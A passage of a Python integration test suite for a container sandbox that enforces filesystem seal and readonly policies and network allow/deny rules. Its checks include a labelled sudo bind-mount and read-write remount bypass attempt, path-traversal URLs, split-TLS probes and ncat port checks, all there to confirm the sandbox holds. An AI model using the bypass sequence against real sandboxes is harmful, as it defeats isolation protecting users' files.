        check(ctx, "MEMBRANE_TARGET_CGROUP=/workload-cgroup" in handler["Config"]["Env"]
              and run(ctx, ["docker", "exec", "membrane-handler-" + a.id, "test", "-f", "/tmp/tracer-ready"], expected=None).returncode == 0,
              "BPF scoped and ready before docker start")
        a.release("start")
        a.wait_for("ready")
        pid = inspect(ctx, "membrane-agent-" + a.id)["State"]["Pid"]
        check(ctx, run(ctx, [*host_prefix, "cat", f"/proc/{pid}/cgroup"]).stdout.strip().startswith("0::/" + parent.lstrip("/") + "/"),
              "workload runs beneath pre-created parent")
        b = sessions.enter_context(held_session(ctx, "session-b"))
        b.wait_for("ready")
        check_handler(ctx, b)
        a.release()
        output_a = a.wait()  # Keep B active through A's inner Docker workload.
        b.release()
        b.wait()
        check(ctx, "inner command completed" in output_a, "inner Docker workload completed")
        check(ctx, "held running=true" in output_a and (a.directory / "drained").exists(),
              "live nested Docker descendant drained before stopping the enforcement handler")
        cleaned(ctx, a)
        cleaned(ctx, b)


def group_26(ctx):
    filesystem_case(ctx, sealed=False)


def group_27(ctx):
    for path in ("config/settings.yaml", "config/secrets.txt", "sealed/readonly/child"):
        target = ctx.workdir / path
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text("fixture data\n")
    config(ctx, "readonly:\n  - config/\n  - sealed/readonly/\nsealed:\n  - config/secrets.txt\n  - sealed/\n")
    copy_policy_workload(ctx.workdir)
    result = membrane(ctx, ["sudo", "python3", "policy-workload.py", "precedence"])
    ctx.output.extend(line for line in result.stdout.splitlines() if line.startswith("PASS "))
    check(ctx, True, "27A overlapping rules start successfully; SEALED dominates READONLY")


def copy_policy_workload(directory):
    shutil.copy2(REPO_ROOT / "scripts/testdata/policy-workload.py", directory / "policy-workload.py")


def filesystem_case(ctx, sealed):
    build_session_workload(ctx)
    base = ctx.workdir
    (base / "secrets/sub").mkdir(parents=True)
    for path, data in (("protected", "protected data\n"), ("secrets/api-key.txt", "api-key-value\n"),
                       ("ordinary", "ordinary\n"), ("replacement", "replacement\n")):
        (base / path).write_text(data)
    (base / "symlink").symlink_to("protected")
    os.link(base / "protected", base / "hardlink")
    shutil.copy2(base / "session-workload", base / "protected-exec")
    config(ctx, ("sealed" if sealed else "readonly") + ":\n  - protected\n  - protected-exec\n  - secrets/\n")
    copy_policy_workload(base)
    # Linux xattr APIs are absent from macOS Python. Prepare metadata using
    # Linux's view of the same workspace, outside any Membrane policy session.
    prepared = run(ctx, ["docker", "run", "--rm", "--network=none", "-v", str(base.resolve()) + ":" + str(base.resolve()),
                         "-w", str(base.resolve()), "--entrypoint=python3", "membrane-agent",
                         "policy-workload.py", "prepare"])
    ctx.output.extend(line for line in prepared.stdout.splitlines() if line.startswith(("PASS ", "SKIP ")))
    protected = base / "protected"
    # Compare the backing files directly. On Docker Desktop also check the VM's
    # view, including Linux xattrs and ACLs unavailable to macOS Python.
    # Send the code over stdin so the guest cannot edit the observer.
    def host_state():
        script = f"""import errno, hashlib, json, os, sys
from pathlib import Path
os.chdir({str(base.resolve())!r})
state = {{}}
for name in ("protected", "hardlink", "protected-exec", "secrets", "secrets/api-key.txt", "secrets/sub"):
    p = Path(name)
    if p.is_dir():
        data = sorted(os.listdir(p))
        s = p.lstat()
    else:
        content = p.read_bytes()
        s = p.lstat()
        # VirtioFS can return the old length on the first read following
        # a Mac write. Never baseline a short read or retry a digest mismatch.
        if len(content) != s.st_size:
            content = p.read_bytes()
            if len(content) != s.st_size:
                raise RuntimeError("inconsistent host file size: " + name)
        data = hashlib.sha256(content).hexdigest()
    attrs = {{}}
    if name == "protected" and sys.platform == "linux":
        for key in ("user.membrane", "system.posix_acl_access"):
            try:
                attrs[key] = os.getxattr(p, key).hex()
            except OSError as error:
                if error.errno not in (errno.ENODATA, errno.ENOTSUP):
                    raise
    state[name] = dict(dev=s.st_dev, ino=s.st_ino, mode=oct(s.st_mode), uid=s.st_uid,
                       gid=s.st_gid, nlink=s.st_nlink, size=s.st_size, mtime=s.st_mtime_ns,
                       ctime=s.st_ctime_ns, data=data, attrs=attrs)
print(json.dumps(state))
"""
        state = json.loads(run(ctx, [sys.executable, "-I", "-"], input=script).stdout)
        if sys.platform == "darwin":
            vm = ["docker", "run", "--rm", "--runtime=runc", "--network=none", "-i",
                  "--mount", f"type=bind,src={base.resolve()},dst={base.resolve()},readonly",
                  "--entrypoint=python3", "membrane-handler", "-I", "-"]
            linux = json.loads(run(ctx, vm, input=script).stdout)
            state.update({"desktop/" + name: fields for name, fields in linux.items()})
        return state

    def check_host(stage):
        actual = host_state()
        changes = [f"{name} {key}: {value} -> {actual[name][key]}"
                   for name, fields in expected.items() for key, value in fields.items()
                   if value != actual[name][key]]
        if changes:
            raise TestFailure(f"protected host state changed {stage}\n" + "\n".join(changes))
        ctx.output.append(f"PASS protected host contents and metadata unchanged {stage}")

    expected = host_state()
    linux_file = "desktop/protected" if sys.platform == "darwin" else "protected"
    for marker, key in (("xattr-supported", "user.membrane"), ("acl-supported", "system.posix_acl_access")):
        if (base / marker).exists():
            check(ctx, key in expected[linux_file]["attrs"], "host observes seeded " + key)
    try:
        with Session(ctx, base, ["sudo", "python3", "policy-workload.py",
                                "sealed" if sealed else "readonly"]) as session:
            session.wait_for("ready")
            check(ctx, protected.read_text() == "protected data\n", "host can read protected object")
            check_host("during session")
            protected.write_text("host modified protected object\n")
            edited = protected.stat()
            (base / "secrets/api-key.txt").write_text("host modified child\n")
            (base / "host-new").write_text("host\n")
            check(ctx, protected.read_text().startswith("host modified"), "host can modify enrolled objects")
            expected = host_state()
            session.release()
            output = session.wait()
            ctx.output.extend(line for line in output.splitlines() if line.startswith("PASS "))
            cleaned(ctx, session)
    finally:
        pending = sys.exc_info()[1]
        try:
            check_host("after teardown")
        except TestFailure as error:
            if pending is None:
                raise
            ctx.output.append("FAIL " + str(error))
    # Reopen after the workload exits so a stale guest page cannot hide writeback.
    with protected.open("rb") as f, mmap.mmap(f.fileno(), 0, access=mmap.ACCESS_READ) as view:
        after = os.fstat(f.fileno())
        check(ctx, os.path.samestat(edited, after) and view[:] == b"host modified protected object\n"
              and (after.st_size, after.st_mode, after.st_uid, after.st_gid, after.st_mtime_ns) ==
                  (edited.st_size, edited.st_mode, edited.st_uid, edited.st_gid, edited.st_mtime_ns),
              "host mapping and metadata unchanged after exit")


def group_28(ctx):
    # A failed readiness signal must abort startup and clean up even after runsc starts.
    env = dict(session_docker_env(ctx), FAIL_RELEASE="1")
    with Session(ctx, ctx.workdir, ["touch", "started"], env=env) as session:
        output = session.wait(expected=None)
        check(ctx, session.process.returncode != 0 and "injected readiness failure" in output
              and not (ctx.workdir / "started").exists(), "failed release prevents workload execution")
        cleaned(ctx, session)


def group_29(ctx):
    directory = (ctx.workdir / "workspace with spaces").resolve()
    directory.mkdir()
    link = ctx.workdir / "launch link"
    link.symlink_to(directory, target_is_directory=True)
    (ctx.workdir / "parent-only").write_text("outside workspace\n")
    sibling = ctx.workdir / "sibling"
    sibling.mkdir()
    (sibling / "host-only").write_text("outside workspace\n")
    command = ["bash", "-c", r'''set -eu
test "$PWD" = "$1"
test "$HOME" = /home/agent
test ! -e /workspace
test ! -L /workspace
test ! -e ../parent-only
test ! -e ../sibling
test ! -e '../launch link'
printf '%s\n' "$PWD" > 'written by agent'
touch ready
while [ ! -e continue ]; do sleep 0.1; done
''', "workspace-check", str(directory)]
    for launch in (directory, link):
        # Preserve the logical launch path so Run's existing EvalSymlinks is exercised.
        terminal = launch == link
        with Session(ctx, launch, [] if terminal else command, terminal=terminal,
                     env=dict(ctx.environment, PWD=str(launch))) as session:
            if terminal:
                os.write(session.terminal[0], (shlex.join(command) + "\nexit\n").encode())
            session.wait_for("ready")
            agent = inspect(ctx, "membrane-agent-" + session.id)
            mounts = {m["Destination"]: m for m in agent["Mounts"]}
            check(ctx, agent["Config"]["WorkingDir"] == str(directory)
                  and str(directory) in mounts and mounts[str(directory)]["Source"] == str(directory)
                  and mounts[str(directory)]["RW"], launch.name + ": canonical writable mount and working directory")
            check(ctx, "/workspace" not in mounts
                  and not any(m["Source"] in {str(p) for p in directory.parents} for m in agent["Mounts"]),
                  launch.name + ": no workspace alias or host parent mount")
            check(ctx, (directory / "written by agent").read_text() == str(directory) + "\n",
                  launch.name + ": command writes to host workspace with spaces; parents and siblings stay isolated")
            session.release()
            session.wait()
            cleaned(ctx, session)
        for name in ("ready", "continue", "written by agent"):
            (directory / name).unlink()

    build_session_workload(ctx)
    run(ctx, [ctx.membrane_cmd, "--no-global-config",
              "--", "bash", "-c", "exit 37"],
        timeout=60, expected=37)
    check(ctx, True, "workload exit 37 preserved")

    with held_session(ctx, "terminal", terminal=True) as terminal:
        terminal.wait_for("ready")
        master, slave = terminal.terminal
        os.write(master, b"membrane-terminal-input\n")
        deadline = time.monotonic() + 10
        while "TTY INPUT membrane-terminal-input" not in terminal.output() and time.monotonic() < deadline:
            time.sleep(0.1)
        check(ctx, "TTY INPUT membrane-terminal-input" in terminal.output(), "terminal input reaches workload")
        os.write(master, b"\x03")
        terminal.wait(expected=130)
        check(ctx, termios.tcgetattr(slave) == terminal.terminal_state, "terminal settings restored after Ctrl-C")
        cleaned(ctx, terminal)


def update_snapshot_workspace(ctx, session, changes):
    # A native observer sees the VM's backing files outside the session.
    command = [sys.executable, "-"]
    if sys.platform == "darwin":
        directory = session.directory.resolve()
        command = ["docker", "run", "--rm", "--runtime=runc", "--network=none", "--cgroupns=host", "-i",
                   "--mount", f"type=bind,src={directory},dst={directory}",
                   "--entrypoint=python3", "membrane-handler", "-I", "-"]
    script = f"""import os
from pathlib import Path
directory = Path({str(session.directory)!r})
cgroup = next(line.split(':', 2)[2] for line in Path('/proc/self/cgroup').read_text().splitlines()
              if line.startswith('0::'))
parents = set({cgroup_names(session.id)!r})
if parents.intersection(Path(cgroup).parts):
    raise RuntimeError('host mutator is inside session cgroup: ' + cgroup)
print('PASS trusted Docker-host mutator outside session cgroup: ' + cgroup, flush=True)
"""
    result = run(ctx, command, input=script + changes + '\n(directory / "continue").touch()\n')
    ctx.output.extend(line for line in result.stdout.splitlines() if line.startswith("PASS "))


def group_30(ctx):
    info = json.loads(run(ctx, ["docker", "info", "--format", "{{json .}}"], ).stdout)
    arch = {"aarch64": "arm64", "x86_64": "amd64"}.get(info["Architecture"], info["Architecture"])
    run(ctx, ["go", "build", "-buildvcs=false", "-o", str(ctx.workdir / "policy-dind"),
              str(REPO_ROOT / "scripts/testdata/policy-dind.go")],
        env=dict(ctx.environment, CGO_ENABLED="0", GOOS="linux", GOARCH=arch))
    for name in ("a", "b", "snapshot", "late"):
        directory = ctx.workdir / name
        directory.mkdir()
        copy_policy_workload(directory)
    a_dir, b_dir = ctx.workdir / "a", ctx.workdir / "b"
    (a_dir / "protected").write_text("sealed\n")
    readonly_dir = ctx.workdir / "additional readonly"
    readonly_dir.mkdir()
    (readonly_dir / "readonly").write_text("readonly\n")
    os.link(readonly_dir / "readonly", a_dir / "readonly")
    os.link(a_dir / "protected", readonly_dir / "sealed-alias")
    (a_dir / ".membrane.yaml").write_text("sealed: [protected]\nmounts: [{path: '../additional readonly', mode: ro}]\n")
    (b_dir / "other").write_text("B sealed\n")
    os.link(a_dir / "protected", b_dir / "protected")
    os.link(b_dir / "other", a_dir / "other")
    (b_dir / ".membrane.yaml").write_text("sealed: [other]\n")
    shutil.copy2(ctx.workdir / "policy-dind", a_dir / "policy-dind")
    with ExitStack() as stack:
        a = stack.enter_context(Session(ctx, a_dir, ["sudo", "python3", "policy-workload.py", "hold"]))
        a.wait_for("ready")
        b = stack.enter_context(Session(ctx, b_dir, ["sudo", "python3", "policy-workload.py", "ordinary"]))
        b.wait_for("ready")
        check_handler(ctx, a, policy=True)
        check_handler(ctx, b, policy=True)
        agent_a, agent_b = inspect(ctx, "membrane-agent-" + a.id), inspect(ctx, "membrane-agent-" + b.id)
        check(ctx, a.id != b.id and agent_a["HostConfig"]["CgroupParent"] != agent_b["HostConfig"]["CgroupParent"], "concurrent policy sessions have distinct cgroups")
        run(ctx, ["docker", "exec", "membrane-handler-" + a.id, "test", "!", "-d", "/trace"])
        check(ctx, (a_dir / "protected").read_text() == "other session write\n", "other session can mutate the same inode")
        run(ctx, ["docker", "exec", "-u", "root", "membrane-agent-" + a.id, "cat", str(a_dir.resolve() / "other")])
        run(ctx, ["docker", "run", "--rm", "--network=none", "-v", str(a_dir) + ":/data", "--entrypoint=python3", "membrane-agent", "-c",
                  "from pathlib import Path; p=Path('/data/protected'); p.read_bytes(); p.write_text('unrelated write\\n')"])
        check(ctx, True, "unrelated Docker container remains unrestricted")
        # Explicit original exploit, executing as sandbox root through sudo.
        run(ctx, ["docker", "exec", "membrane-agent-" + a.id, "sudo", "mkdir", "-p", "/tmp/workspace-copy"])
        run(ctx, ["docker", "exec", "membrane-agent-" + a.id, "sudo", "mount", "--bind", str(a_dir.resolve()), "/tmp/workspace-copy"])
        # Use the alias without spaces for remount (mount's target lookup can
        # fail on escaped paths), with explicit source and target arguments.
        run(ctx, ["docker", "exec", "membrane-agent-" + a.id, "sudo", "mount", "-o", "remount,rw,bind",
                  str(a_dir.resolve()), "/tmp/workspace-copy"])
        probe = """import errno, os
assert not os.statvfs('/tmp/workspace-copy').f_flag & os.ST_RDONLY
for name, readable in [('protected', False), ('readonly', True)]:
 for flags, allowed in [(os.O_RDONLY, readable), (os.O_WRONLY, False)]:
  try: fd = os.open('/tmp/workspace-copy/' + name, flags)
  except OSError as e:
   if allowed or e.errno != errno.EACCES: raise
  else:
   os.close(fd)
   if not allowed: raise RuntimeError('mount alias bypass: ' + name)
"""
        run(ctx, ["docker", "exec", "membrane-agent-" + a.id, "sudo", "python3", "-c", probe])
        check(ctx, True, "F-005 sudo bind-mount alias and rw remount preserve selectors and additional readonly mount policy")
        run(ctx, ["docker", "exec", "membrane-agent-" + a.id, "sudo", str(a_dir.resolve() / "policy-dind")], timeout=90)
        check(ctx, True, "inner Docker descendant remains subject to policy")
        b.release(); b.wait(); cleaned(ctx, b)
        a.release(); a.wait(); cleaned(ctx, a)

    env = session_docker_env(ctx)
    # A successful BPF load alone cannot prove the LSM is active. Exercise the
    # real handler without changing the host's boot settings or securityfs.
    inactive = ctx.workdir / "lsms"
    inactive.write_text("capability,apparmor,bpf_test")
    (ctx.workdir / "empty-dir").mkdir()
    for name, fault, message in (
        ("load", dict(FAIL_BPF="1"), "load filesystem policy BPF"),
        ("inactive", dict(TEST_LSM_FILE=str(inactive)), "requires active BPF LSM"),
        ("unreadable", dict(TEST_LSM_FILE=str(ctx.workdir / "empty-dir")), "cannot read /sys/kernel/security/lsm"),
        ("missing", dict(TEST_LSM_FILE=str(ctx.workdir / "missing-lsms")), "missing-lsms"),
    ):
        failed_dir = ctx.workdir / name
        failed_dir.mkdir()
        (failed_dir / "protected").write_text("secret\n")
        (failed_dir / ".membrane.yaml").write_text("sealed: [protected]\n")
        failure_env = dict(env, BPF_FAILURE_ARTIFACTS=str(failed_dir), **fault)
        with Session(ctx, failed_dir, ["touch", "first-instruction"], env=failure_env) as failed:
            output = failed.wait(expected=None)
            check(ctx, failed.process.returncode != 0 and message in output, name + ": LSM setup failure aborts clearly")
            check(ctx, not (failed_dir / "first-instruction").exists(), "failed policy never starts workload")
            check(ctx, not (failed_dir / "agent-created").exists()
                  and "Handler ready." not in (failed_dir / "failed-handler.log").read_text(),
                  "failed policy neither signals ready nor creates agent")
            cleaned(ctx, failed)

    directory = ctx.workdir / "snapshot"
    for name in ("late", "moved", "tree"):
        (directory / name).mkdir()
    (directory / ".env").write_text("startup sealed\n")
    os.link(directory / ".env", directory / "old-alias")
    (directory / "ordinary").write_text("ordinary\n")
    (directory / "readonly-old").write_text("readonly original\n")
    (directory / ".membrane.yaml").write_text("sealed: [.env, tree/]\nreadonly: [readonly-old]\n")
    with Session(ctx, directory, ["sudo", "python3", "policy-workload.py", "snapshot"]) as snapshot:
        snapshot.wait_for("ready")
        update_snapshot_workspace(ctx, snapshot, r'''
(directory / ".env").rename(directory / "renamed-env")
(directory / ".env").write_text("replacement\n")
(directory / "late/.env").write_text("late\n")
(directory / "ordinary").rename(directory / "moved/.env")
(directory / "temp").write_text("replacement\n")
os.replace(directory / "temp", directory / "readonly-old")
(directory / "tree/new").write_text("new\n")
''')
        output = snapshot.wait()
        ctx.output.extend(line for line in output.splitlines() if line.startswith("PASS "))
        cleaned(ctx, snapshot)

    directory = ctx.workdir / "late"
    (directory / ".membrane.yaml").write_text("sealed: [.env]\n")
    with Session(ctx, directory, ["sudo", "python3", "policy-workload.py", "late-only"]) as late:
        late.wait_for("ready")
        check_handler(ctx, late)
        check(ctx, bool(inspect(ctx, "membrane-agent-" + late.id)["HostConfig"]["CgroupParent"]), "empty snapshot still has a supervised workload cgroup")
        processes = run(ctx, ["docker", "top", "membrane-handler-" + late.id, "-eo", "pid,comm"]).stdout.splitlines()[1:]
        commands = {line.split(maxsplit=1)[1].strip() for line in processes}
        check(ctx, "tracer" not in commands, "empty snapshot does not instantiate filesystem BPF")
        update_snapshot_workspace(ctx, late, r'(directory / ".env").write_text("late\n")')
        output = late.wait()
        ctx.output.extend(line for line in output.splitlines() if line.startswith("PASS "))
        cleaned(ctx, late)


def workload_cgroup(ctx, session):
    parent = inspect(ctx, "membrane-agent-" + session.id)["HostConfig"]["CgroupParent"]
    return "/sys/fs/cgroup/" + parent.lstrip("/")


def host_root():
    if sys.platform != "darwin":
        return []
    return ["docker", "run", "--rm", "--runtime=runc", "--network=none", "--read-only",
            "--cap-drop=ALL", "--security-opt=no-new-privileges", "--cgroupns=host", "--pid=host",
            "--mount", "type=bind,src=/sys/fs/cgroup,dst=/sys/fs/cgroup,readonly",
            "--mount", "type=bind,src=/sys/fs/bpf,dst=/sys/fs/bpf,readonly",
            "--entrypoint=/usr/bin/env", "membrane-handler"]


def lifecycle_session(ctx, token, *, policy=False, env=None):
    directory = ctx.workdir / token
    directory.mkdir()
    (directory / "protected").write_text("secret\n")
    (directory / ".membrane.yaml").write_text("sealed: [protected]\n" if policy else "{}\n")
    command = ["python3", "-c", """import json, os, time
from pathlib import Path
def identity(stage):
    files = {}
    for name in ('.', 'alive', 'protected'):
        try:
            s = os.stat(name)
            files[name] = dict(uid=s.st_uid, gid=s.st_gid, mode=oct(s.st_mode),
                               dev=s.st_dev, ino=s.st_ino)
        except OSError as error:
            files[name] = str(error)
    print('WORKLOAD_IDENTITY', json.dumps(dict(stage=stage, uid=os.getresuid(),
          gid=os.getresgid(), groups=os.getgroups(), files=files,
          uid_map=Path('/proc/self/uid_map').read_text(),
          gid_map=Path('/proc/self/gid_map').read_text())), flush=True)
identity('startup')
try:
    with Path('alive').open('w') as heartbeat:
        heartbeat.write(f'{time.monotonic_ns():020d}')
        heartbeat.flush()
        Path('ready').write_text('ready')
        while not Path('continue').exists():
            heartbeat.seek(0)
            heartbeat.write(f'{time.monotonic_ns():020d}')
            heartbeat.flush()
            time.sleep(0.02)
    Path('completed').touch()
except OSError:
    identity('failure')
    raise
"""]
    return Session(ctx, directory, command, env=env)


def group_31(ctx):
    # Keep B running while A fails. Pause only A's CLI so that handler-side
    # fail-stop is proven independently of host-side cleanup.
    with lifecycle_session(ctx, "survivor", policy=True) as survivor:
        survivor.wait_for("ready")
        survivor_cgroup = workload_cgroup(ctx, survivor)
        for component in ("tracer", "dns-proxy", "mitmproxy"):
            with lifecycle_session(ctx, component, policy=(component == "tracer")) as session:
                session.wait_for("ready")
                handler = "membrane-handler-" + session.id
                check_handler(ctx, session, policy=(component == "tracer"))
                cgroup = workload_cgroup(ctx, session)
                # The regular cgroup namespace is read-only; the only writable
                # cgroup mount is the separate, scoped workload control mount.
                run(ctx, ["docker", "exec", handler, "python3", "-c", """from pathlib import Path
import os, sys
mounts = [line.split() for line in Path('/proc/mounts').read_text().splitlines()]
assert [(m[1]) for m in mounts if m[2] == 'cgroup2' and 'rw' in m[3].split(',')] == ['/workload-cgroup']
for path in (sys.argv[1], '/workload-cgroup/../' + Path(sys.argv[1]).name):
    assert not Path(path).exists(), path
assert os.access('/workload-cgroup/cgroup.kill', os.W_OK)
assert Path('/workload-cgroup/cgroup.events').read_text().splitlines().count('populated 1') == 1
""", survivor_cgroup])
                check(ctx, True, component + ": handler cannot access concurrent session cgroup")
                if sys.platform == "darwin" or os.access("/sys/fs/bpf", os.X_OK):
                    run(ctx, [*host_root(), "test", "!", "-e", "/sys/fs/bpf/membrane/" + session.id])
                    check(ctx, True, component + ": active policy needs no pin directory")
                else:
                    ctx.output.append(f"SKIP {component}: active policy pin directory check requires access to /sys/fs/bpf")
                os.kill(session.process.pid, signal.SIGSTOP)
                try:
                    # Process namespace PIDs, read from the actual direct children.
                    run(ctx, ["docker", "exec", handler, "python3", "-c", r"""from pathlib import Path
import os, signal, sys
wanted = 'mitmdump' if sys.argv[1] == 'mitmproxy' else sys.argv[1]
pids = []
for pid in Path('/proc/1/task/1/children').read_text().split():
    args = Path('/proc/' + pid + '/cmdline').read_bytes().split(b'\0')
    if any(Path(arg.decode()).name == wanted for arg in args if arg):
        pids.append(int(pid))
assert len(pids) == 1, pids
os.kill(pids[0], signal.SIGKILL)
""", component], expected=None)
                    status = run(ctx, ["docker", "wait", handler], timeout=15).stdout.strip()
                    check(ctx, status.isdigit() and int(status) != 0, component + ": handler exits nonzero without CLI help")
                    events = run(ctx, [*host_root(), "cat", cgroup + "/cgroup.events"]).stdout
                    check(ctx, "populated 0" in events.splitlines(), component + ": workload subtree drained before handler exit")
                    before = (session.directory / "alive").read_text()
                    time.sleep(0.1)
                    check(ctx, (session.directory / "alive").read_text() == before
                          and not (session.directory / "completed").exists(), component + ": workload killed")
                    events_b = run(ctx, [*host_root(), "cat", survivor_cgroup + "/cgroup.events"], expected=None)
                    populated = events_b.returncode == 0 and "populated 1" in events_b.stdout.splitlines()
                    detail = "" if populated else "\n" + survivor.details("still running")
                    check(ctx, populated, component + ": session B stays populated" + detail)
                    before_b = (survivor.directory / "alive").read_text()
                    time.sleep(0.1)
                    check(ctx, (survivor.directory / "alive").read_text() != before_b, component + ": session B remains running")
                    denied = run(ctx, ["docker", "exec", "membrane-agent-" + survivor.id, "cat", str(survivor.directory.resolve() / "protected")], expected=None)
                    check(ctx, denied.returncode != 0 and "Permission denied" in denied.stderr,
                          component + ": session B filesystem enforcement remains attached")
                finally:
                    os.kill(session.process.pid, signal.SIGCONT)
                session.wait(expected=None)
                check(ctx, session.process.returncode != 0, component + ": host reports session failure")
                cleaned(ctx, session)
        survivor.release()
        survivor.wait()
        cleaned(ctx, survivor)

    with lifecycle_session(ctx, "handler-killed", policy=True) as session:
        session.wait_for("ready")
        run(ctx, ["docker", "kill", "--signal=KILL", "membrane-handler-" + session.id])
        session.wait(expected=None, timeout=45)
        check(ctx, session.process.returncode != 0 and not (session.directory / "completed").exists(),
              "host notices handler death and kills workload")
        cleaned(ctx, session)

    for sig in (signal.SIGINT, signal.SIGTERM, signal.SIGHUP):
        with lifecycle_session(ctx, "cli-" + sig.name, policy=True) as session:
            session.wait_for("ready")
            session.process.send_signal(sig)
            session.wait(expected=None, timeout=45)
            check(ctx, not (session.directory / "completed").exists(), sig.name + ": workload terminated")
            cleaned(ctx, session)
            path = Path(session.env["HOME"]) / ".membrane/sessions" / session.id / "logs" / ("membrane-handler-" + session.id + ".log.gz")
            with gzip.open(path, "rt") as log:
                text = log.read()
            check(ctx, "tracer exited cleanly" in text and "exited unexpectedly" not in text,
                  sig.name + ": orderly loader shutdown")


def group_32(ctx):
    denied = """  - dest: https://httpbin.org
    http:
      - methods: [DELETE, PATCH]
        paths: [/v1/items, /anything/other]
"""
    config(ctx, 'allow: [httpbin.org]\ndeny:\n' + denied)
    for flag, version in (('--http1.1', '1.1'), ('--http2', '2')):
        result = membrane(ctx, ['curl', '-sS', '-m', '5', flag, '-o', '/dev/null',
                               '-w', '%{http_version} %{http_code}', '-X', 'DELETE',
                               'https://httpbin.org/v1/items'])
        check(ctx, result.stdout.strip() == version + ' 403',
              f'32 HTTP/{version} deny under bare-host allow (got {result.stdout.strip()!r})')
    for method, path, expected in (
        ('DELETE', '/v1/items?anything=1', '403'),
        ('DELETE', '/v1/items/child?x=/../../public', '403'),
        ('DELETE', '/v1/items/', '403'),
        ('PATCH', '/anything/other', '403'),
        ('GET', '/v1/items?anything=1', '404'),
        ('DELETE', '/v1/items-extra', '404'),
        ('GET', '/anything/other', '200'),
    ):
        http(ctx, f'32 HTTP deny {method} {path}', expected,
             'https://httpbin.org' + path, method=method, curl_options=['--path-as-is'])
    for rules in ('  - unrelated.example\n' + denied, denied + '  - unrelated.example\n'):
        config(ctx, 'allow: [httpbin.org]\ndeny:\n' + rules)
        http(ctx, '32 deny order and CLI allow cannot bypass veto', '403',
             'https://httpbin.org/v1/items?anything=1', method='DELETE',
             options=['--allow=https://httpbin.org/v1/items'])

    config(ctx, """allow: [httpbin.org]
deny:
  - dest: httpbin.org
    ports: [8443]
    http:
      - methods: [GET]
""")
    http(ctx, '32 HTTP deny on a different port leaves HTTPS usable', '200',
         'https://httpbin.org/anything/other')
    config(ctx, """allow: [https://httpbin.org/anything/other]
deny:
  - dest: '*'
    http:
      - methods: [GET]
""")
    http(ctx, '32 broad deny vetoes narrow allow', '403',
         'https://httpbin.org/anything/other')

    # Queries do not change allow matching either, and still reach the server.
    config(ctx, 'allow: [https://httpbin.org/anything/items]\ndeny: []\n')
    result = membrane(ctx, ['curl', '-fsS', '--path-as-is',
                           'https://httpbin.org/anything/items?x=/../../public'])
    body = json.loads(result.stdout)
    check(ctx, body['args']['x'] == '/../../public' and '/anything/items?' in body['url'],
          '32 pathname-only matching preserves the forwarded query')


def group_33(ctx):
    config(ctx, 'allow: [github.com]\ndeny: [{dest: github.com, http: [{methods: [DELETE]}]}]\n')
    exit_status(ctx, '33 HTTP deny preserves allowed raw SSH', 0,
                ['bash', '-c', 'sleep 3 | ncat -w3 github.com 22 2>&1 | grep -q SSH'])

    config(ctx, """allow: [github.com]
deny:
  - dest: github.com
    ports: [22]
""")
    exit_status(ctx, '33 hostname TCP deny blocks SSH with broad allow', 0,
                ['bash', '-c', '! { sleep 3 | ncat -w3 github.com 22 2>&1 | grep -q SSH; }'])
    http(ctx, '33 hostname TCP deny leaves port 443 usable', '200', 'https://github.com/')

    config(ctx, 'allow: [{dest: 8.8.8.8, ports: [53/udp]}]\ndeny: []\n')
    exit_status(ctx, '33 UDP opt-in works without denies', 0, ['dig', '@8.8.8.8', 'github.com'])
    config(ctx, """allow:
  - dest: 8.8.8.8
    ports: [53/udp]
deny:
  - dest: 8.8.8.0/24
    ports: [53/udp]
""")
    exit_status(ctx, '33 CIDR UDP deny vetoes UDP opt-in', 0,
                ['bash', '-c', 'dig @8.8.8.8 github.com; test "$?" -eq 9'])

    config(ctx, """allow: ['*']
deny:
  - dest: '*.github.com'
    ports: [443]
""")
    exit_status(ctx, '33 wildcard transport deny beats any-host allow', 0,
                ['bash', '-c', 'curl -sf -m 5 https://api.github.com/; test "$?" -eq 28'])
    http(ctx, '33 wildcard transport deny leaves apex usable', '200', 'https://github.com/')

    config(ctx, """deny: [httpbin.org]
""")
    dns(ctx, '33 deny-only hostname does not authorize DNS', 'NXDOMAIN', ['dig', 'httpbin.org'])
    config(ctx, """allow: [https://httpbin.org/anything/root]
deny: ['*']
""")
    exit_status(ctx, '33 broad transport deny vetoes narrow URL allow', 0,
                ['bash', '-c', 'curl -sf -m 5 https://httpbin.org/anything/root; test "$?" -eq 28'])


def group_34(ctx):
    policy_home = ctx.workdir / 'policy-home'
    env = isolated_home(ctx, policy_home)
    global_file = policy_home / '.membrane/config.yaml'
    global_file.write_text("""allow: [httpbin.org]
deny:
  - dest: httpbin.org
    http: [{methods: [DELETE], paths: [/anything/global]}]
""")
    config(ctx, """allow: [httpbin.org]
deny:
  - dest: httpbin.org
    http: [{methods: [DELETE], paths: [/anything/workspace]}]
""")
    for path, skip, expected in (('global', False, '403'), ('workspace', False, '403'),
                                 ('global', True, '200'), ('workspace', True, '403')):
        result = membrane(ctx, ['curl', '-sS', '-o', '/dev/null', '-w', '%{http_code}',
                                '-X', 'DELETE', 'https://httpbin.org/anything/' + path], env=env,
                          options=['--no-global-config=' + str(skip).lower(), '--allow=httpbin.org'])
        check(ctx, result.stdout.strip() == expected,
              f'34 {path} deny with no-global-config={skip}, workspace/global/CLI allows')

    for rule in ('{dest: httpbin.org, ports: [53/udp], http: [{methods: [GET]}]}',
                 '{dest: https://httpbin.org/v1, ports: [443, 443/udp], http: []}'):
        config(ctx, 'allow: [httpbin.org]\ndeny: [' + rule + ']\n')
        result = membrane(ctx, ['echo', 'workload-started'], expected=None)
        check(ctx, result.returncode != 0 and 'UDP ports cannot be combined' in result.stderr
              and 'workload-started' not in result.stdout,
              '34 unsupported UDP HTTP/path deny fails before workload starts')


def group_35(ctx):
    config(ctx, """allow: [httpbin.org]
deny:
  - dest: httpbin.org
    http: [{methods: [DELETE], paths: [/anything/private]}]
""")
    # Real sockets through the handler: split both the TLS ClientHello and the
    # HTTP method, without disabling certificate verification.
    result = membrane(ctx, ['python3', '-c', r'''
import socket, ssl, time
for secure, method, expected in ((False, 'DELETE', b'403'), (True, 'DELETE', b'403'),
                                  (True, 'GET', b'200')):
    with socket.create_connection(('httpbin.org', 443 if secure else 80), timeout=10) as sock:
        sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        if secure:
            incoming, outgoing = ssl.MemoryBIO(), ssl.MemoryBIO()
            tls = ssl.create_default_context().wrap_bio(incoming, outgoing, server_hostname='httpbin.org')
            first = True
            def flush():
                global first
                data = outgoing.read()
                if first and data:
                    sock.sendall(data[:1])
                    time.sleep(0.2)
                    data, first = data[1:], False
                if data:
